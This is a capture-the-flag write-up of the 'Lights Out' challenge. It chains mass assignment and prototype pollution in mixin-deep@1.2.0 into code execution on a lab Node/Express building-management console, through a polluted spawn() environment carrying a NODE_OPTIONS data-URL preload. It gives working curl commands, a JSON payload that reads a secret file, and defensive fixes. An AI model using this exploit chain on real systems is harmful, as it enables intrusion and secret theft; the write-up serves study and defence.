# Lights Out — prototype pollution into `NODE_OPTIONS` code execution

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Final Broadcast |
| **Category** | Web Exploitation (WX) |
| **Difficulty** | Expert · 340 pts |
| **Target** | `10.2.105.46:8080` — Helix BMS (Node/Express retro-SCADA console) |
| **Flag** | `FLAG{helix_bms_csw22_prototype_pollution_rce_9f4c2a}` |

**Print edition:** [`pdf/lights-out.pdf`](../pdf/lights-out.pdf)


## TL;DR

Helix BMS is a Node/Express building-management console whose handout is a single `package.json`
naming `mixin-deep@1.2.0` — the pre-fix prototype-pollution gadget. Two flaws chain: `PATCH
/api/users/me` does `Object.assign(user, body)`, so a freshly registered tenant can mass-assign
`tier: operator` onto its own record; then `POST /api/config/import` merges a "vendor parameter
bundle" into live config with `mixinDeep(config.cfg, bundle)`, whose deep merge follows `__proto__`
straight into `Object.prototype`. The diagnostics route reads its `child_process.spawn()` options
through the same config getter, so a polluted `env` becomes the probe's environment — and a Node
child that parses `NODE_OPTIONS="--import data:text/javascript,…"` executes attacker code with no
file drop, returning the deploy-time secret in the HTTP response.

## The brief

> ANCHOR, your handler, has saved the hardest street-level target for the final hour: Helix BMS, the
> self-hosted building-management operator console for a 22-floor tower, now captured and wired into
> the Signal Grid. One retro-SCADA desk drives HVAC setpoints, door-access states, lighting, zone
> schedules and a staff/tenant roster, and intelligence says Korivo, the AI that steers The
> Broadcaster's attacks, is poised to throw the whole building into the final broadcast. Get onto the
> box and recover the console's operator-provisioning secret. The secret exists only inside the
> running console container: it is materialised on-box at deploy time and is readable solely by the
> unprivileged service account that runs the application.

**Flag format:** `FLAG{recovered_secret}` · **Skills:** Web Exploitation (WX)

## What we were looking at

| Item | Detail |
|---|---|
| Target | `http://10.2.105.46:8080` |
| Service | Helix BMS console (Node/Express), SPA front end, diagnostics child process |
| Supplied artefacts | `package.json` — dependency manifest only |
| Credentials | none; tenant registration is open to anyone |

The story is a building-management desk for a 22-floor tower, and the secret is deliberately
designed to be unreadable from any API, download or log surface — it only exists on-box, owned by
the `helix` service account, so the only way to read it is to execute code *as* that account. The
only attachment was a dependency manifest, which is a strong indication that the vulnerability is in a
library rather than in custom logic — and of the five named dependencies, only one carries a public
prototype-pollution history.

## Attack chain at a glance

```text
 [1] /api/register                  open tenant registration
      │  PATCH /api/users/me  →  Object.assign(user, body)  →  {"tier":"operator"}
      ▼
 [2] POST /api/config/import        mixinDeep(config.cfg, bundle)
      │  guard only inspects bundle.diagnostics own keys → {"__proto__":{"env":{…}}} slips past
      ▼
 [3] Object.prototype polluted      parameterDump() is for...in → keys appear in the ACTIVE SET
      │  (JSON.stringify of /api/zones stays clean — that is the tell)
      ▼
 [4] /api/diagnostics/run           spawn() reads config.get("diagnostics.env")
      │  NODE_OPTIONS="--import data:text/javascript,<our module>" → child runs our code
      └─▶ execSync cat /opt/helix/secrets/operator_provisioning.secret
          FLAG{helix_bms_csw22_prototype_pollution_rce_9f4c2a}
```

## Reconnaissance

1. Fingerprint the service.

```bash
$ curl -sI http://10.2.105.46:8080/
HTTP/1.1 200 OK
ETag: W/"159b-1a13abc85e0"
Content-Type: text/html; charset=UTF-8

$ curl -s http://10.2.105.46:8080/package.json   # 404 — public/ is the only static root
```

**Read:** a standard Express SPA; the dependency manifest in the handout is the whole attack
surface. It lists `body-parser`, `cookie-parser`, `cookie-session`, `express`, and
`mixin-deep@1.2.0` — the pre-1.3.1 prototype-pollution version. Everything else was plumbing.

2. Read the SPA to map the API.

```bash
$ curl -s http://10.2.105.46:8080/app.js | head
```

**Read:** `/app.js` names the whole API surface — `/api/register`, `/api/login`, `/api/users/me`,
`/api/users`, `/api/zones`, `/api/schedules`, `/api/config`, `/api/config/import`,
`/api/diagnostics`, `/api/diagnostics/run`. Anonymous access returns `401 {"error":"auth_required"}`;
`/api/config` additionally requires `tier === "operator"`.

3. Register a tenant account (open to anyone).

```bash
$ curl -s -X POST http://10.2.105.46:8080/api/register \
    -H 'Content-Type: application/json' \
    -d '{"username":"davey1","password":"Password123!","company":"ACME","floor":"3"}'
{"id":"U-0001","username":"davey1",...,"tier":"tenant",...}
```

## The investigation

### Hypothesis 1 — the tier is mass-assignable

`src/routes/users.js` shows `router.patch('/users/me', requireLogin, ...)` doing
`Object.assign(user, body)` with no field allow-list. Sending `{"tier":"operator"}` on our own
record echoed back `"tier":"operator"` — and `requireOperator` re-reads the user from the store on
every request, so the escalation was immediate with no re-login.

### Hypothesis 2 — `mixinDeep` is the prototype-pollution sink

`src/routes/config.js` posts a "vendor parameter bundle" into `mixinDeep(config.cfg, bundle)`. The
guard `overridesDeskLaunchParameters(bundle)` inspects only `bundle.diagnostics` own keys, so moving
`__proto__` to the top level walks the deep merge into `Object.prototype` and bypasses it entirely.
`parameterDump()` is a `for...in` copy, which surfaced the polluted keys in the ACTIVE PARAMETER SET
dump even though they lived on the prototype.

### Hypothesis 3 — the polluted values reach `spawn()`

`src/routes/diagnostics.js` reads `config.get('diagnostics.env')` and passes it to
`child_process.spawn()` as the probe's environment. Once `Object.prototype.env` is polluted, the
property resolves at any depth and becomes the probe's entire environment. The probe is itself a
Node script, so `NODE_OPTIONS` — which accepts `--import data:text/javascript,…` — executes code
before the probe runs.

### Hypothesis 4 — the pollution must survive into the diagnostics child process

Two experiments pinned down how the polluted values actually flow. Setting `Object.prototype.shell`
to a non-existent binary made `/api/diagnostics/run` answer `{"error":"probe_failed"}`, proving the
spawn options are read from the prototype at call time, not captured at config import. Setting a
bogus `Object.prototype.cwd` changed nothing, confirming the route only reads `shell`, `env`,
`timeout` and `argv0` — of which `env` is the useful one. The key design constraint is that the probe
is itself a Node process: `PROBE_HELPER` is resolved once at module load (so `diagnostics.helper` is
cosmetic), but the child's environment is parsed by a fresh Node runtime, which is exactly the
surface `NODE_OPTIONS` reaches.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Pointing `diagnostics.helper` at `/usr/bin/id` | normal probe block, no execution | `PROBE_HELPER` is resolved once at module load; the helper path is cosmetic at runtime |
| Setting `Object.prototype.shell = "/nonexistent_shell_xyz"` | `{"error":"probe_failed"}` | the spawn options are inherited from the prototype — proof the merge landed globally |
| Setting a bogus `Object.prototype.cwd` | no change | the route never passes `cwd`; only `shell`/`env`/`timeout`/`argv0` influence the launch |
| `find ... \( ... \)` inside `execSync` | shell syntax error echoed in stderr | `execSync` uses `/bin/sh` (dash), so payloads must avoid `\(` grouping |
| Omitting `PATH` from the polluted `env` | `probe_failed` | replacing `env` replaces the whole environment, so the `#!/usr/bin/env node` shebang breaks without `PATH` |

The pattern: every failed probe confirmed a boundary of the merge and the spawn sink. They were
calibration, not dead ends — each one named exactly which option the route actually reads.

## The breakthrough

The guard `overridesDeskLaunchParameters()` is a textbook incomplete mitigation: it validates a
nested path (`bundle.diagnostics.shell/env/argv0`) while the merge sink accepts the prototype path.
JSON keeps `__proto__` as an own enumerable key, and `mixinDeep` recurses into `target.__proto__`
(which resolves to `Object.prototype`) instead of assigning a data property. So the "desk-fixed
launch parameters" check never sees the keys that actually reach `spawn()`. The word "desk-fixed" in the guard's name is the
tell — it implies a human reviewer already tried and failed to close this exact hole, which is
precisely why the challenge rewards reading the guard's shape rather than just the merge.

## Exploitation

### Step 1 — escalate to operator

```bash
curl -s -X PATCH http://10.2.105.46:8080/api/users/me -b cookies.txt \
  -H 'Content-Type: application/json' -d '{"tier":"operator"}'
```

### Step 2 — pollute `Object.prototype.env` with a `NODE_OPTIONS` preload

The probe is a Node script, so its environment is parsed by a fresh Node process. `NODE_OPTIONS`
accepts `--import`, and `--import` accepts a `data:` URL:

```python
code = "import{execSync}from'node:child_process';execSync(\"id; cat /opt/helix/secrets/operator_provisioning.secret\",{stdio:'inherit'})"
NODE_OPTIONS = "--import data:text/javascript," + percent_encode(code)
```

Everything after `data:text/javascript,` is percent-encoded so the option is a single
whitespace-free token that survives `NODE_OPTIONS` splitting; the URL decoder restores the code. The
bundle:

```json
{
  "__proto__": {
    "env": {
      "PATH": "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
      "NODE_OPTIONS": "--import data:text/javascript,import%7BexecSync%7Dfrom%27node%3Achild_process%27%3BexecSync%28...%29"
    },
    "shell": false
  }
}
```

`"shell": false` matters only because an earlier probe of the guard had left
`Object.prototype.shell` set to a bogus wrapper; a clean instance needs only the `env` branch.

```text
POST /api/config/import   -> {"ok":true,"message":"parameter bundle applied to 22 zones",...}
POST /api/diagnostics/run {"zone":"Z-01"}
```

### Step 3 — read the deploy-time secret as the service account

`POST /api/diagnostics/run` returns the child's stdout/stderr, so the payload output comes straight
back in the JSON response:

```text
uid=10001(helix) gid=10001(helix) groups=10001(helix)
93f5112cfcae
FLAG{helix_bms_csw22_prototype_pollution_rce_9f4c2a}
```

`/entrypoint.sh` (readable, `root:root 0755`) documents the design: the platform injects
`HELIX_OPERATOR_PROVISIONING_SECRET`, the entrypoint writes it before the privilege drop, and the
console never sees the raw value again:

```sh
SECRET_FILE="/opt/helix/secrets/operator_provisioning.secret"
umask 077
printf '%s' "$HELIX_OPERATOR_PROVISIONING_SECRET" > "${SECRET_FILE}.tmp"
chown 10001:10001 "${SECRET_FILE}.tmp"; chmod 0400 "${SECRET_FILE}.tmp"
mv "${SECRET_FILE}.tmp" "$SECRET_FILE"
unset HELIX_OPERATOR_PROVISIONING_SECRET
exec setpriv --reuid=10001 --regid=10001 --init-groups --bounding-set=-all \
     --inh-caps=-all --ambient-caps=-all --no-new-privs \
     /usr/local/bin/node /opt/helix/server.js
```

```text
$ ls -la /opt/helix/secrets
-r-------- 1 helix helix 52 operator_provisioning.secret
$ cat /opt/helix/secrets/operator_provisioning.secret
FLAG{helix_bms_csw22_prototype_pollution_rce_9f4c2a}
```

## Capturing the flag

```text
FLAG{helix_bms_csw22_prototype_pollution_rce_9f4c2a}
```

Validation: the value came back in the diagnostics response as the stdout of our injected preload,
read from the exact file `/entrypoint.sh` names as the secret's only on-box copy, and matched the
brief's `FLAG{recovered_secret}` shape.

## How we solved it — reasoning

1. **The handout was the vulnerability statement.** A manifest naming only `mixin-deep@1.2.0` is
   pointing at one package; the pre-1.3.1 version is the known pollution gadget.
2. **The SPA named the sinks before we found the bug.** The "CONFIG IMPORT — VENDOR PARAMETER
   BUNDLE" panel JSON-parses a free-form object and POSTs it to `/api/config/import`; the DIAGNOSTIC
   panel says "launch parameters come from the active parameter set". A merge sink and a `spawn()`
   sink, described in the UI copy.
3. **We verified the pollution was global, not local.** After an import containing `__proto__`, the
   config dump listed the injected keys, but `/api/zones` (a `JSON.stringify` of seeded objects) did
   not. Visible through `for...in`, invisible through `JSON.stringify` — the signature of a polluted
   `Object.prototype`.
4. **Two probes proved the spawn options are inherited.** `shell="/nonexistent_shell_xyz"` made the
   route answer `probe_failed`; a bogus `cwd` changed nothing. Only options the route reads —
   `shell`, `env`, `timeout`, `argv0` — have an effect, which told us `env` was usable.
5. **RCE had to be environment-based, not file-based.** The box is read-only for the service
   account, but the probe is *itself* a Node process, so replacing its environment hands the child a
   `NODE_OPTIONS` preload that runs before `zone_probe.js` — no file on disk needed.
6. **Output came back through the app's own response body.** The malformed first payload's stderr
   proved the preload was executing even when the command was wrong; `id` then confirmed
   `uid=10001(helix)`, and `/entrypoint.sh` named the exact secret file.

The running thread through all six steps is that no single vulnerability was enough on its own. The
mass-assignment bug needed a tenant account; the tenant escalation needed the merge to reach a sink
the app actually reads; and the polluted `env` needed a child that is itself a Node process. Each
link was confirmed with its own negative control before the next was attempted, which is why the
whole chain held together on the first clean run.

## Traps and gotchas

- **Prototype pollution is in-process state.** The console was restarted once mid-run and
  `config.cfg` came back clean; re-send the import bundle after any console restart.
- **`env` replaces the probe's whole environment.** `PATH` must be included or the
  `#!/usr/bin/env node` shebang fails and the route returns `probe_failed`.
- **`PROBE_HELPER` is resolved at module load** — `diagnostics.helper` is cosmetic at runtime; only
  `shell`/`env`/`argv0`/`timeout` influence the launch.
- **The `helix.sid` cookie prints truncated** (`eyJ1aW...EifQ==`) but is valid; use the jar rather
  than retyping it.

## Defending against this

- Pin `mixin-deep` to ≥1.3.1 (or drop it entirely in favour of a merge that rejects
  `__proto__`/`constructor`/`prototype`), and add a regression test that a `{"__proto__":{...}}`
  body never pollutes `Object.prototype`.
- Fix the mass-assignment hole with an explicit field allow-list on `PATCH /api/users/me`.
- Never build `spawn()` options from a merged config object; read them from explicit own-property
  access, and treat `NODE_OPTIONS` as untrusted input for any child Node process.
- Keep `requireOperator` checking a server-side, non-mass-assignable role rather than a field on the
  mutable user record.
- Treat `NODE_OPTIONS` and the rest of the child's environment as untrusted: strip it before spawning
  any helper process, or pass an explicit allow-listed environment.

## Appendix — key commands

```bash
# tier escalation
curl -s -X PATCH http://10.2.105.46:8080/api/users/me -b cookies.txt \
  -H 'Content-Type: application/json' -d '{"tier":"operator"}'

# prototype pollution + RCE via spawn options
curl -s -X POST http://10.2.105.46:8080/api/config/import -b cookies.txt \
  -H 'Content-Type: application/json' \
  -d '{"__proto__":{"env":{"PATH":"/usr/bin:/bin","NODE_OPTIONS":"--import data:text/javascript,<urlencoded js>"}}}'

# run the child, receive its stdout
curl -s -X POST http://10.2.105.46:8080/api/diagnostics/run -b cookies.txt \
  -H 'Content-Type: application/json' -d '{"zone":"Z-01"}'
```

## Tags

`prototype-pollution`, `mixin-deep`, `nodejs`, `express`, `mass-assignment`, `child_process-spawn`, `NODE_OPTIONS`, `--import-data-url`, `rce`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(10.2.105.46), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
